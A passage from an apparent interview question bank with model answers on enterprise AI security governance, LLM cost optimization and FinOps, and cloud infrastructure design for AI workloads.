> 2. Investigate how the records were exposed (missing permission filter? injection?).
> 3. Fix the root cause (permission filtering at retrieval, output checks).
> 4. Check logs for real-world exploitation.
> 5. Handle legal and notification duties.
> 6. Retest with the pentesters; add regression tests.

**Q651.** Design a policy for what employees may and may not paste into AI tools, plus the technical enforcement.

<!-- answer -->
> **Answer:** **Policy:** never paste secrets, customer personal data, or confidential documents into unapproved AI tools; use approved tools for company data.
>
> **Enforcement:** DLP that detects and blocks sensitive data on AI websites, block unapproved AI sites, provide approved tools, training, and monitoring.

**Q652.** How do you architect approval for AI tools that employees adopt independently?

<!-- answer -->
> **Answer:**
>
> - A simple request form for new AI tools.
> - Fast risk review (security, privacy, legal).
> - Approved tool list visible to everyone.
> - Low-risk tools approved quickly; high-risk get full review.

**Q653.** Design a strategy for detecting shadow AI usage on the corporate network.

<!-- answer -->
> **Answer:**
>
> - Monitor network/DNS traffic to known AI service domains.
> - Check browser extensions and SaaS logins (CASB tools).
> - Look at expense reports for AI subscriptions.
> - Survey employees.
> - Respond with approved alternatives, not just blocks.

**Q654.** How would you evaluate the security posture of an AI vendor in a procurement review?

<!-- answer -->
> **Answer:**
>
> - Certifications (SOC 2, ISO 27001).
> - Data handling: retention, training on customer data, location.
> - Encryption and key management.
> - Access controls and logging.
> - Incident response and breach notification.
> - Pen test results; AI-specific risks (injection, model security).

**Q655.** Design controls so that an agent's compromise cannot escalate into lateral movement.

<!-- answer -->
> **Answer:**
>
> - Give the agent minimal, narrow credentials.
> - Network segmentation: it can only reach its tools.
> - No admin rights; no access to credential stores beyond its own.
> - Monitor for unusual access.
> - Short-lived tokens.

**Q656.** How do you architect for the case where the model itself is the untrusted component?

<!-- answer -->
> **Answer:**
>
> - Treat the model's output as untrusted input.
> - Validate all outputs and tool calls in code.
> - Enforce permissions outside the model.
> - Approvals for risky actions.
> - Sandbox anything it runs.

**Q657.** Design a dual-control mechanism for high-risk agent actions.

<!-- answer -->
> **Answer:**
>
> - High-risk actions need **two different people** to approve.
> - The system enforces it (the requester cannot approve).
> - Both approvals are logged.
> - Time limits on approvals.

**Q658.** How do you architect audit evidence that satisfies SOC 2 for an AI system?

<!-- answer -->
> **Answer:**
>
> - Access control evidence: SSO, roles, access reviews.
> - Change management: prompt/model changes reviewed and tested.
> - Monitoring and incident logs.
> - Vendor reviews for model providers.
> - Data protection: encryption, retention.
> - Collect evidence automatically and keep it ready.

**Q659.** Design a security architecture that supports both innovation speed and control. What do you actually trade?

<!-- answer -->
> **Answer:** What you trade: some speed and flexibility for safety.
>
> - Make safe paths easy: approved tools, templates, self-service.
> - Light controls for low-risk work; strict controls for high-risk.
> - Automate checks (policy-as-code) so reviews are fast.
> - Accept a little risk in experiments (sandboxes, fake data) to move faster.

**Q660.** Whiteboard a complete AI security reference architecture spanning identity, network, data, model, and application layers.

<!-- answer -->
> **Answer:**
>
> - **Identity:** SSO, MFA, per-user delegated tokens, workload identities for services and agents.
> - **Network:** private endpoints, egress allowlists, segmentation.
> - **Data:** classification, DLP/PII redaction, encryption, retention, access-aware retrieval.
> - **Model:** approved models, AI gateway, guardrails, red teaming, provenance checks.
> - **Application:** injection defenses, output validation, tool permissions, approvals, sandboxing.
> - **Across all:** logging, monitoring, incident response, and governance.

---

[↑ Back to contents](#contents)

<a id="section-8"></a>

## Section 8 — Cost Optimization & FinOps (Q661–Q740)

### 8.1 Foundational (Q661–Q685)

**Q661.** What are the cost drivers of an LLM application, ranked?

<!-- answer -->
> **Answer:** Usually, from biggest to smallest:
>
> 1. **Model input tokens** (long prompts, documents, history, tool definitions).
> 2. **Model output tokens** (often several times more expensive per token).
> 3. **Number of calls** (agents, retries, multi-step chains).
> 4. **Choice of model** (big vs. small).
> 5. **Infrastructure:** vector DB, compute, storage.
> 6. **People and operations.**
> 7. **Embeddings, logging, and evaluation.**

**Q662.** Explain the difference between input token cost and output token cost, and why it matters.

<!-- answer -->
> **Answer:** Output tokens usually cost **several times more** than input tokens (often 4–5×), because generating text is slower and harder than reading it.
>
> It matters because: long answers and reasoning are expensive; asking for shorter answers saves more per token; but huge inputs (long contexts) can still dominate total cost because there are so many of them.

**Q663.** What is cost per successful task and why is it better than cost per call?

<!-- answer -->
> **Answer:** **Cost per successful task** = total cost ÷ number of tasks completed correctly.
>
> It's better because a cheap call that fails (needs retries, human fixes, or a second try) is not really cheap. It shows the real cost of getting the job done.

**Q664.** Define unit economics for an AI feature.

<!-- answer -->
> **Answer:** **Unit economics** = the cost and value **per unit** of the feature — for example per conversation, per document, or per ticket resolved.
>
> Compare cost per unit with revenue or savings per unit to see whether the feature makes or loses money as it scales.

**Q665.** What is prompt caching and how does it change cost math?

<!-- answer -->
> **Answer:** Prompt caching stores the repeated start of your prompts (system prompt, documents). Later requests read that part at a **much lower price** (and faster).
>
> Cost math: if 80% of each prompt is a cached prefix, input costs can drop dramatically for repeated use. You pay a little extra to write the cache the first time.

**Q666.** Explain batch processing discounts and their trade-offs.

<!-- answer -->
> **Answer:** Batch APIs give about **50% off** if you can wait for results (up to 24 hours).
>
> Trade-offs: slower results, more complex code (submit, poll, collect), and not usable for live users.

**Q667.** What is provisioned throughput and when does it beat on-demand pricing?

<!-- answer -->
> **Answer:** **Provisioned throughput** = paying a fixed price for reserved capacity.
>
> It beats on-demand when traffic is **high and steady**, so the reserved capacity is mostly used, and when you need guaranteed capacity and stable latency.

**Q668.** Define the cost profile of a vector database.

<!-- answer -->
> **Answer:** Vector DB costs come from:
>
> - **Memory/storage:** number of vectors × dimension size (plus index overhead).
> - **Compute** for queries (QPS) and indexing.
> - **Replicas** for availability and speed.
> - **Writes/updates** and re-indexing.
>
> Memory is usually the biggest part for large indexes.

**Q669.** What drives embedding cost, and is it usually significant?

<!-- answer -->
> **Answer:** Embedding cost depends on how many tokens you embed (documents + queries) and the model price.
>
> It's **usually small** compared to LLM generation cost, because embedding models are cheap. It becomes significant when you re-embed huge corpora often (for example full re-indexes).

**Q670.** Explain GPU cost drivers for self-hosted inference.

<!-- answer -->
> **Answer:**
>
> - GPU rental or purchase price (the biggest).
> - How busy the GPUs are (idle time is waste).
> - Model size (bigger models need more/better GPUs).
> - Context length and concurrency (memory needs).
> - Engineers to run it, power, networking, and storage.

**Q671.** What is GPU utilization and why is 30% utilization a cost problem?

<!-- answer -->
> **Answer:** **GPU utilization** = how much of the time the GPU is actually doing useful work.
>
> At 30%, you pay for 100% of the GPU but use only 30% — so your real cost per request is about 3× higher than it could be. Fix with batching, autoscaling, sharing GPUs, or using an API instead.

**Q672.** Define the cost impact of context window growth in a multi-turn conversation.

<!-- answer -->
> **Answer:** In a chat, each new turn usually sends the **whole history** again. So turn 20 includes turns 1–19. Cost per turn keeps growing, and total cost grows roughly with the square of the conversation length. Fix with prompt caching, summarizing old turns, and trimming.

**Q673.** What is a semantic cache's expected hit rate and cost benefit?

<!-- answer -->
> **Answer:** Hit rates vary a lot: often **10–30%** for general assistants, and higher (40%+) for repetitive FAQ-style use cases.
>
> Benefit: each hit saves a full model call. Example: 20% hit rate saves ~20% of model cost, minus the cache's own cost and the risk of wrong matches.

**Q674.** Explain how retries multiply cost invisibly.

<!-- answer -->
> **Answer:** Each retry is another full paid request. Retries happen at many layers (SDK, gateway, app, agent), so one failure can become 5–10 paid calls. Agents may also "retry" by repeating steps. You don't see it unless you track calls per user task. Use retry limits and budgets.

**Q675.** What is the cost impact of an agent loop with no turn limit?

<!-- answer -->
> **Answer:** With no turn limit, an agent can loop for hundreds of steps, and each step resends a growing context. Cost can grow from cents to many dollars (or thousands of dollars across users) for one task. Always set step limits and cost budgets.

**Q676.** Define showback vs. chargeback.

<!-- answer -->
> **Answer:**
>
> - **Showback:** show each team what they spent, without charging them.
> - **Chargeback:** actually charge each team from their own budget.

**Q677.** What is a cost anomaly and how would you detect one?

<!-- answer -->
> **Answer:** A **cost anomaly** is spending that is unusually high compared to the normal pattern (for example 3× normal for this hour).
>
> Detect it by comparing actual spend with expected spend (based on time of day and history), alerting on large differences, and also watching cost per request.

**Q678.** Explain the relationship between latency optimization and cost optimization — when do they conflict?

<!-- answer -->
> **Answer:** Often they help each other: shorter prompts, caching, and smaller models are both cheaper and faster.
>
> They conflict when: speed requires paying more (bigger GPUs, provisioned capacity, fast modes, parallel calls), or cost savings add delay (batch APIs, queues, cheaper slower models).

**Q679.** What is the cost of an evaluation suite and how do you keep it sustainable?

<!-- answer -->
> **Answer:** Cost = number of test cases × model calls per case × price, plus judge model costs and human review.
>
> Keep it sustainable: small smoke tests on every change, full suites less often, cheaper judge models, caching results for unchanged parts, and batch APIs.

**Q680.** Define the total cost of ownership components for an enterprise AI platform.

<!-- answer -->
> **Answer:** TCO includes:
>
> - Model usage (tokens).
> - Infrastructure (compute, vector DB, storage, networking).
> - Software licenses and tools.
> - People (platform, AI, data, security engineers).
> - Data preparation and labeling.
> - Evaluation and monitoring.
> - Security, compliance, and support.

**Q681.** What is the hidden cost of a fine-tuned model?

<!-- answer -->
> **Answer:** Hidden costs of fine-tuning:
>
> - Preparing and labeling training data.
> - Training runs and experiments.
> - Hosting the custom model (often higher price or your own GPUs).
> - Re-training when data changes or the base model is updated.
> - Testing and maintenance.
> - Lock-in to a specific base model.

**Q682.** Explain reserved capacity commitments and their risk.

<!-- answer -->
> **Answer:** Reserved commitments give discounts if you promise to pay for a set amount of capacity or spend.
>
> Risk: if usage drops, models change, or you find a cheaper option, you still pay. Commit only to your stable baseline, for short terms.

**Q683.** What is the cost of data egress in a multi-cloud AI architecture?

<!-- answer -->
> **Answer:** Cloud providers charge to move data out of their network (egress). In multi-cloud setups, moving documents, embeddings, or logs between clouds can add large, often surprising costs. Keep data and compute in the same cloud and region when possible.

**Q684.** Define the cost of human review in a human-in-the-loop system.

<!-- answer -->
> **Answer:** Human review cost = number of items reviewed × minutes per item × cost per minute.
>
> Example: 10,000 items × 2 minutes × $1/minute = $20,000. Reduce it by reviewing only risky or low-confidence items and making review tools fast.

**Q685.** What is the cost of an incident caused by an AI error, and how do you model it?

<!-- answer -->
> **Answer:** Model it as: probability of the error × impact per error.
>
> Impact includes: refunds or fines, staff time to fix, customer churn, legal costs, and reputation damage.
>
> Example: 0.5% of 10,000 decisions × $2,000 each = $100,000 per period. Compare this with the cost of prevention controls.

### 8.2 Intermediate & Scenario (Q686–Q740)

**Q686.** A customer spends $180k/month on inference. Walk through your optimization plan in priority order.

<!-- answer -->
> **Answer:**
>
> 1. **Measure:** break down spend by feature, model, tokens, and calls.
> 2. **Quick wins:** prompt caching, trimming prompts and context, fixing retries/loops.
> 3. **Model routing:** cheaper models for simple requests.
> 4. **Answer caching** for repeated questions.
> 5. **Batch API** for offline work.
> 6. **Output limits** and lower effort where possible.
> 7. **Commitments/negotiation** for remaining steady spend.
>
> Check quality after each step.

**Q687.** Design a cost model for an AI feature before it is built.

<!-- answer -->
> **Answer:**
>
> - Estimate users, requests per user per day, and tokens per request (input and output).
> - Multiply by model prices.
> - Add infrastructure (vector DB, compute) and tools.
> - Add people and operations.
> - Build low/expected/high scenarios.
> - Calculate cost per unit (per user, per task) and compare with value.

**Q688.** How do you forecast AI spend for a product with unknown adoption?

<!-- answer -->
> **Answer:**
>
> - Use scenarios (low, medium, high adoption).
> - Start from a pilot's real usage per user.
> - Model growth curves and update monthly with real data.
> - Set budgets with alerts and caps.
> - Add a buffer for surprises.

**Q689.** Design a tiered model routing strategy and quantify its savings.

<!-- answer -->
> **Answer:**
>
> - Tier 1 (small model): simple requests, maybe 60% of traffic.
> - Tier 2 (medium): normal requests, 30%.
> - Tier 3 (large): hard requests, 10%.
>
> Savings example: if all traffic used the large model at $10 per 1,000 requests, routing could bring it to about 0.6×$1 + 0.3×$4 + 0.1×$10 = **$2.80** — a 72% reduction, if quality holds.

**Q690.** How would you cut a RAG system's cost by 60% without hurting quality?

<!-- answer -->
> **Answer:**
>
> - Retrieve fewer, better chunks (rerank; send 5 instead of 20).
> - Prompt caching for the system prompt.
> - Cheaper model for simple questions.
> - Cache answers for common questions.
> - Shorter outputs.
> - Smaller or quantized vectors to cut vector DB cost.
>
> Measure quality on the eval set after each change.

**Q691.** Design a prompt optimization program: what do you shorten first?

<!-- answer -->
> **Answer:** Shorten first (lowest risk to highest):
>
> 1. Unused tool definitions.
> 2. Repeated or outdated instructions.
> 3. Long examples (shorten or reduce number).
> 4. Retrieved context (fewer, better chunks).
> 5. Conversation history (summarize).
> 6. Output length.
>
> Test after each change.

**Q692.** How do you measure whether caching is working, and what confounds the measurement?

<!-- answer -->
> **Answer:**
>
> - Check cache hit metrics from the provider (cached tokens) and your cache logs.
> - Compare costs with and without caching.
>
> Confounders: traffic changes, different request mix, model or price changes, and seasonal patterns — compare similar periods or run an A/B test.

**Q693.** Design a budget enforcement mechanism that doesn't break production.

<!-- answer -->
> **Answer:**
>
> - Soft limits first: alerts at 50%, 80%, 90%.
> - At 100%: downgrade to cheaper models or slow down, rather than a hard stop for critical features.
> - Exempt critical paths with approval.
> - Fast exception process.
> - Clear messages to teams.

**Q694.** How would you architect per-tenant cost caps with graceful degradation?

<!-- answer -->
> **Answer:**
>
> - Track spend per tenant in real time.
> - As they near their cap: switch to cheaper models, shorter answers, or caching.
> - At the cap: limit to essential features or queue requests; notify the tenant to upgrade.
> - Never cut off silently.

**Q695.** Design a cost dashboard for an executive audience. What are the five metrics?

<!-- answer -->
> **Answer:** Five metrics:
>
> 1. Total AI spend vs. budget.
> 2. Cost per business unit (per task, per user).
> 3. Value delivered (savings/revenue) vs. cost (ROI).
> 4. Spend by team/product.
> 5. Forecast for the next quarter.

**Q696.** How do you attribute cost to a business outcome rather than a service?

<!-- answer -->
> **Answer:**
>
> - Tag each request with the business process or outcome (for example "claim processed," "ticket resolved").
> - Link requests to the final outcome (via IDs).
> - Cost per outcome = total cost of all requests for that outcome.

**Q697.** Design an approach to identify the 5% of users driving 60% of cost.

<!-- answer -->
> **Answer:**
>
> - Aggregate cost per user from request logs.
> - Sort users by cost; find the top 5%.
> - Look at what they do (long documents, heavy agents, abuse?).
> - Decide: optimize their usage, price it, or limit it.

**Q698.** How would you handle a single query that costs $12 to answer?

<!-- answer -->
> **Answer:**
>
> - Find why it costs $12: huge context, many agent steps, expensive model.
> - Is the answer worth $12? If yes, maybe fine.
> - If not: limit context, cap steps, use a cheaper model, cache, or require approval for expensive queries.

**Q699.** Design a strategy for reducing output tokens without reducing answer usefulness.

<!-- answer -->
> **Answer:**
>
> - Ask for concise answers in the prompt with a clear format.
> - Use bullet points instead of long paragraphs.
> - Remove filler text (repeating the question, long intros).
> - Set reasonable output limits.
> - Test that users still find answers helpful.

**Q700.** How do you decide whether to summarize conversation history or truncate it?

<!-- answer -->
> **Answer:**
>
> - **Summarize** when old turns contain important information (decisions, facts).
> - **Truncate** (drop old turns) when older parts aren't needed (simple Q&A).
> - Often: keep recent turns, summarize older ones.
> - Test quality on long conversations.

**Q701.** Design an approach to reduce cost in an agent system making 25 tool calls per task.

<!-- answer -->
> **Answer:**
>
> - Give better, combined tools so fewer calls are needed.
> - Run independent calls in parallel (saves time, and fewer back-and-forth turns).
> - Cache tool results.
> - Use a smaller model for simple steps.
> - Plan first, then execute.
> - Trim tool outputs.

**Q702.** How do you evaluate whether a reasoning model's extra cost is justified?

<!-- answer -->
> **Answer:**
>
> - Test on your real tasks with and without reasoning.
> - Compare accuracy and cost.
> - Calculate value: does the accuracy gain save more money (fewer errors, less human review) than it costs?
> - Use reasoning only for tasks where it clearly pays off.

**Q703.** Design a self-hosting business case including staffing and opportunity cost.

<!-- answer -->
> **Answer:** Include:
>
> - GPU costs (24/7, with headroom).
> - Staff: ML/infra engineers (salaries), on-call.
> - Setup time and delay to launch.
> - Ongoing maintenance and upgrades.
> - **Opportunity cost:** what else those engineers could build.
>
> Compare with API costs at expected volume.

**Q704.** At what volume does self-hosting break even? Show your model and assumptions.

<!-- answer -->
> **Answer:** Break-even volume = monthly self-host cost ÷ API cost per unit of volume.
>
> Example assumptions: self-host = $30K GPUs + $40K staff = $70K/month. API = $3 per million tokens (blended). Break-even = 70,000 ÷ 3 ≈ **23 billion tokens/month**. Above that, self-hosting may be cheaper — if quality is equal and GPUs stay well used.

**Q705.** How do you optimize GPU utilization for a bursty workload?

<!-- answer -->
> **Answer:**
>
> - Autoscale GPU nodes with traffic.
> - Batch requests together on the GPU.
> - Share GPUs across models or workloads.
> - Use queues to smooth bursts.
> - Send extra burst traffic to an API instead of buying more GPUs.

**Q706.** Design a strategy for using spot/preemptible capacity for AI workloads.

<!-- answer -->
> **Answer:**
>
> - Use spot capacity for **interruptible** work: batch inference, embedding jobs, evaluations, training.
> - Save checkpoints often so interrupted jobs can resume.
> - Keep live user traffic on regular capacity.
> - Mix spot and on-demand.

**Q707.** How would you reduce vector DB cost for a 200M-vector index?

<!-- answer -->
> **Answer:**
>
> - Quantize vectors (int8 or binary).
> - Reduce dimensions (smaller models or Matryoshka truncation).
> - Remove duplicates and old vectors.
> - Move rarely used data to cheaper disk-based tiers.
> - Right-size replicas.

**Q708.** Explain how dimensionality reduction affects cost and quality.

<!-- answer -->
> **Answer:** Fewer dimensions = smaller vectors, less memory and storage, faster search → lower cost.
>
> But too few can lose meaning, lowering search quality. Test recall at different sizes and pick the smallest that keeps quality acceptable.

**Q709.** Design a data lifecycle policy for embeddings and logs.

<!-- answer -->
> **Answer:**
>
> - **Embeddings:** keep while the source document exists; delete with the source; archive cold data to cheaper storage.
> - **Logs:** detailed logs 30–90 days, then aggregate or delete; audit logs as required by law.
> - Automatic deletion rules.

**Q710.** How do you reduce the cost of an evaluation suite that runs on every commit?

<!-- answer -->
> **Answer:**
>
> - Run a small smoke test on every commit; the full suite only on merges or nightly.
> - Only run tests affected by the change.
> - Cache results for unchanged prompts.
> - Use cheaper judge models; batch APIs for big runs.

**Q711.** Design a sampling strategy for production evaluation that keeps cost bounded.

<!-- answer -->
> **Answer:**
>
> - Evaluate a fixed small percentage (for example 1%) of traffic.
> - Increase sampling for high-risk and low-confidence cases; decrease for well-known easy cases.
> - Set a monthly evaluation budget cap.

**Q712.** How would you handle a 3x cost spike detected at 2am?

<!-- answer -->
> **Answer:**
>
> 1. Check the cost dashboard: which feature, team, or model?
> 2. Look for loops, retries, abuse, or a recent deploy.
> 3. Stop the cause (kill switch, rate limit, roll back).
> 4. Confirm spending returns to normal.
> 5. Investigate fully in the morning; add alerts or limits.

**Q713.** Design a cost regression test for prompt changes.

<!-- answer -->
> **Answer:**
>
> - In CI, run the eval set and record tokens and cost per test case.
> - Compare with the baseline.
> - Fail or warn if cost increases by more than a set percentage (for example 10%).

**Q714.** How do you prevent a well-meaning prompt improvement from doubling spend?

<!-- answer -->
> **Answer:**
>
> - Show token and cost changes in every prompt pull request.
> - Cost regression tests in CI.
> - Canary releases with cost monitoring.
> - Require approval for changes that increase cost a lot.

**Q715.** Design a chargeback model that changes team behavior, not just accounting.

<!-- answer -->
> **Answer:**
>
> - Charge teams for what they use, clearly and quickly (monthly or weekly).
> - Give them dashboards and tips to save.
> - Make cheaper options visible (for example cheaper model prices).
> - Reward savings (let teams keep part of their savings).

**Q716.** How do you handle a business unit that refuses to pay for shared platform costs?

<!-- answer -->
> **Answer:**
>
> - Explain the value they receive (security, tools, savings from shared contracts).
> - Use a fair, simple allocation (by usage).
> - Get leadership agreement on the funding model.
> - Consider funding the base platform centrally and charging only for usage.

**Q717.** Design a negotiation position for an enterprise agreement with a model provider.

<!-- answer -->
> **Answer:**
>
> - Know your current and forecast volume.
> - Ask for volume discounts, committed-use pricing, and price protection.
> - Data terms: no training on your data, retention, residency.
> - SLAs and support levels.
> - Flexibility: ability to switch models within the agreement, exit terms.
> - Use competing offers as leverage.

**Q718.** How do you build a cost/benefit case for prompt caching to a skeptical engineering lead?

<!-- answer -->
> **Answer:**
>
> - Show the numbers from your own traffic: how many tokens are repeated per request.
> - Calculate savings (for example 70% of input tokens cached → X dollars/month).
> - Point out the latency improvement too.
> - Show the implementation effort is small.
> - Run a small experiment to prove it.

**Q719.** Design an approach to model cost for a product with a flat-fee customer contract.

<!-- answer -->
> **Answer:**
>
> - Estimate cost per customer from expected usage.
> - Set usage limits or "fair use" in the contract.
> - Monitor per-customer cost and margin.
> - Optimize heavy users' costs (caching, routing).
> - Price high enough to cover heavy usage, or add overage fees.

**Q720.** How do you price an AI feature for external customers given variable inference cost?

<!-- answer -->
> **Answer:**
>
> - Measure cost per unit (per task or per 1,000 requests).
> - Choose a pricing model: per seat with limits, per usage, or tiers.
> - Add a margin above expected cost.
> - Include limits or overage fees to protect against heavy users.
> - Review pricing as model costs change.

**Q721.** Design guardrails against denial-of-wallet on a freemium AI product.

<!-- answer -->
> **Answer:**
>
> - Strict limits on the free tier (requests per day, input size).
> - Cheaper models for free users.
> - Require sign-up, verify email or phone.
> - Bot detection and abuse monitoring.
> - Global spending caps.

**Q722.** How would you architect for a 10x traffic increase without a 10x cost increase?

<!-- answer -->
> **Answer:**
>
> - Caching (answers and prompts).
> - Model routing to cheaper models.
> - Better efficiency per request (shorter prompts).
> - Volume discounts and committed pricing.
> - Autoscaling and efficient infrastructure.
>
> Cost then grows slower than traffic.

**Q723.** Design a plan to move 40% of traffic from a frontier model to a smaller one, safely.

<!-- answer -->
> **Answer:**
>
> 1. Find request types where the smaller model performs well (eval tests).
> 2. Route those types to the smaller model.
> 3. Start with 5% of that traffic; compare quality and feedback.
> 4. Increase step by step to 40%.
> 5. Automatic rollback if quality drops.

**Q724.** How do you quantify the cost of quality regressions when downgrading models?

<!-- answer -->
> **Answer:**
>
> - Measure quality drop on evals (for example 3% more wrong answers).
> - Estimate the cost of each wrong answer (rework, support tickets, lost customers).
> - Compare the cost of extra errors with the savings from the cheaper model.

**Q725.** `[AWS]` Design a cost optimization plan for a Bedrock-heavy architecture.

<!-- answer -->
> **Answer:**
>
> - Prompt caching on Bedrock models.
> - Batch inference for offline jobs.
> - Provisioned throughput only for steady baseline.
> - Route to cheaper models for simple tasks.
> - Monitor costs with tags, Cost Explorer, and CloudWatch.
> - Reduce token usage.

**Q726.** `[MSFT]` Design quota and PTU management for Azure OpenAI across 15 teams.

<!-- answer -->
> **Answer:**
>
> - Share PTUs across teams via a gateway (for example API Management).
> - Give each team a guaranteed share and allow borrowing unused capacity.
> - Pay-as-you-go deployments handle overflow.
> - Per-team rate limits and usage tracking.
> - Review allocation monthly.

**Q727.** `[GOOG]` Design cost controls for a Vertex AI deployment with committed use discounts.

<!-- answer -->
> **Answer:**
>
> - Commit only to steady baseline usage.
> - Budgets and alerts in Cloud Billing.
> - Quotas per project.
> - Labels for cost attribution.
> - Batch prediction for offline work.
> - Regular review of usage vs. commitments.

**Q728.** `[SFDC]` How would you model the cost of AI features consumed inside a Salesforce org?

<!-- answer -->
> **Answer:**
>
> - Count AI usage per user or per feature (for example per generated email or summary).
> - Include Salesforce AI credits or license costs and any external model costs.
> - Map usage to business value (time saved per seller).
> - Report cost per user per month.

**Q729.** `[ANTH]` A customer's spend is dominated by repeated long system prompts. Diagnose and fix.

<!-- answer -->
> **Answer:**
>
> - Check: is the same long system prompt sent every time? Is prompt caching enabled?
> - Fix: turn on prompt caching with the system prompt as a stable prefix; remove anything that changes in that prefix (dates, IDs); shorten the prompt if possible.
> - Verify with cache-read token counts.

**Q730.** `[OAI]` Design usage-based pricing for an AI SaaS product that protects margin.

<!-- answer -->
> **Answer:**
>
> - Charge per usage unit (for example per task or credit) with a margin above cost.
> - Include monthly minimums or plans with credits.
> - Overage pricing for heavy use.
> - Different prices for different model tiers.
> - Monitor margins per customer.

**Q731.** Design an approach for cost-aware model selection at request time.

<!-- answer -->
> **Answer:**
>
> - Estimate the difficulty of each request.
> - Know the cost and quality of each model.
> - Pick the cheapest model expected to meet the quality bar.
> - Escalate to a better model if the result fails checks.
> - Consider the remaining budget for the user/tenant.

**Q732.** How do you handle the cost of maintaining three model providers for redundancy?

<!-- answer -->
> **Answer:**
>
> - Keep a **primary** provider for most traffic and a **backup** with light traffic.
> - Shared gateway and prompt templates reduce maintenance.
> - Automate testing on all providers.
> - Decide if three is really needed — two may be enough.

**Q733.** Design a plan to reduce total AI TCO by 30% over 12 months across an enterprise.

<!-- answer -->
> **Answer:**
>
> - **Quarter 1:** measure and set baselines; quick wins (caching, prompt trimming).
> - **Quarter 2:** model routing, consolidate duplicate tools/platforms.
> - **Quarter 3:** negotiate contracts, commitments for baseline.
> - **Quarter 4:** infrastructure optimization, chargeback, retire unused projects.
>
> Track savings monthly.

**Q734.** How do you decide when to stop optimizing cost?

<!-- answer -->
> **Answer:** Stop when:
>
> - The next savings are small compared to the engineering effort.
> - Further cuts would hurt quality or speed.
> - Cost is well within budget and margins are healthy.
>
> Then monitor and revisit when usage or prices change.

**Q735.** Present the cost story to a CFO who thinks AI is a science project.

<!-- answer -->
> **Answer:**
>
> - Focus on business results: "This AI saves $X per month in support costs" or "makes Y more revenue."
> - Show cost vs. value with real numbers.
> - Show cost controls (budgets, monitoring).
> - Show a clear plan with milestones.
> - Compare with the cost of not doing it (competitors).

**Q736.** Design an approach to prove ROI for an AI platform investment.

<!-- answer -->
> **Answer:**
>
> - Set baseline metrics before launch (time, cost, errors).
> - Measure after launch.
> - Calculate savings and new revenue.
> - Subtract the full platform cost.
> - ROI = (benefits − costs) ÷ costs.
> - Report regularly.

**Q737.** How do you model the cost of an AI system that replaces 20 FTEs of manual work?

<!-- answer -->
> **Answer:**
>
> - **Before:** 20 FTEs × fully loaded cost (for example $80K) = $1.6M/year.
> - **After:** AI costs (models, platform) + remaining staff (review, exceptions, maybe 5 FTEs) + build and maintenance.
> - Savings = before − after.
> - Include transition costs and risks (error rates).

**Q738.** Design cost observability that ties a trace to a dollar amount.

<!-- answer -->
> **Answer:**
>
> - Each trace has spans for model calls and tool calls.
> - Each span records tokens and model; a function calculates cost.
> - Sum costs per trace.
> - Store the dollar amount in the trace and in cost reports.

**Q739.** How do you handle a provider price increase mid-contract?

<!-- answer -->
> **Answer:**
>
> - Check the contract terms (price protection?).
> - Calculate the impact.
> - Short term: optimize usage (caching, routing).
> - Negotiate with the provider.
> - Evaluate alternative providers (easier thanks to the gateway).

**Q740.** Whiteboard an end-to-end FinOps architecture for enterprise AI: metering, attribution, budgeting, and optimization.

<!-- answer -->
> **Answer:**
>
> - **Metering:** the AI gateway records tokens, model, and cost for every request.
> - **Attribution:** tags for team, feature, tenant, user; cloud resource tags.
> - **Budgeting:** budgets per team/feature with alerts and caps.
> - **Optimization:** dashboards, anomaly detection, recommendations (caching, routing), regular reviews.
> - **Reporting:** showback/chargeback to finance; ROI tracking.

---

[↑ Back to contents](#contents)

<a id="section-9"></a>

## Section 9 — Cloud & Infrastructure (Q741–Q820)

### 9.1 Foundational (Q741–Q765)

**Q741.** Compare the AI service stacks of AWS, Azure, and Google Cloud at the architecture level.

<!-- answer -->
> **Answer:** All three offer similar layers, with different names:
>
> - **Models:** AWS Bedrock; Azure OpenAI / AI Foundry; Google Vertex AI (Gemini + Model Garden).
> - **Search/RAG:** Amazon OpenSearch, Kendra, Bedrock Knowledge Bases; Azure AI Search; Vertex AI Search.
> - **ML platform:** SageMaker; Azure Machine Learning; Vertex AI.
> - **Agents:** Bedrock Agents; Azure AI Agent Service; Vertex Agent Builder.
> - **Identity:** IAM; Entra ID; Google IAM.
>
> Differences: which models are available, how they integrate with each company's ecosystem (Microsoft 365, Google Workspace, AWS services), regions, and pricing.

**Q742.** What is a landing zone and what does an AI landing zone add?

<!-- answer -->
> **Answer:** A **landing zone** is a pre-built, secure cloud foundation: account structure, networking, identity, security rules, and logging.
>
> An **AI landing zone** adds: approved AI services and models, private endpoints to them, an AI gateway, data classification rules, GPU quotas, cost tracking for AI, and AI-specific guardrails.

**Q743.** Explain VPC design considerations for AI workloads.

<!-- answer -->
> **Answer:**
>
> - Put AI workloads in **private subnets**.
> - Use **private endpoints** to AI and data services.
> - Control outbound traffic (egress firewall or proxy with allowlists).
> - Separate subnets for apps, data, and GPU nodes.
> - Plan enough IP addresses for autoscaling.
> - Connect to on-prem via VPN or dedicated links.

**Q744.** What is a private endpoint and why do enterprises require it for AI services?

<!-- answer -->
> **Answer:** A **private endpoint** gives a cloud service (like a model API) a private IP address **inside your network**, so traffic never goes over the public internet.
>
> Enterprises require it for security (no public exposure), compliance, and to prevent data leaving through unapproved paths.

**Q745.** Define region, availability zone, and their relevance to AI availability design.

<!-- answer -->
> **Answer:**
>
> - **Region:** a geographic area with cloud data centers (for example "EU West").
> - **Availability zone (AZ):** separate data centers inside a region, with independent power and networking.
>
> For AI availability: run across multiple AZs to survive a data center failure, and across regions to survive a regional outage (also check model availability per region).

**Q746.** What is data residency and how does it constrain model choice?

<!-- answer -->
> **Answer:** **Data residency** means data must stay in a specific country or region by law or contract.
>
> It limits model choice because you can only use models offered in that region (with processing staying there). Some newer models may not be available in every region yet.

**Q747.** Explain the shared responsibility model as applied to managed AI services.

<!-- answer -->
> **Answer:**
>
> - **Provider is responsible for:** the security of the cloud — data centers, hardware, the managed model service, its infrastructure.
> - **You are responsible for:** security **in** the cloud — who has access, what data you send, your prompts, your app's security, configuration, logging, and how you use outputs.

**Q748.** What is an identity federation and why does it matter for multi-cloud AI?

<!-- answer -->
> **Answer:** **Identity federation** lets one identity system (for example Entra ID or Okta) be trusted by other systems, so users and services log in once and use the same identity everywhere.
>
> For multi-cloud AI: one set of identities and permissions across AWS, Azure, and Google — easier security and consistent audit trails, without separate accounts in each cloud.

**Q749.** Define autoscaling for inference workloads and why it's harder than for web workloads.

<!-- answer -->
> **Answer:** Autoscaling adds or removes servers based on load.
>
> For inference it is harder because: GPUs are expensive and sometimes scarce; loading models takes a long time (slow cold starts); request durations vary a lot; and CPU usage is not a good signal — you need metrics like queue length or GPU usage.

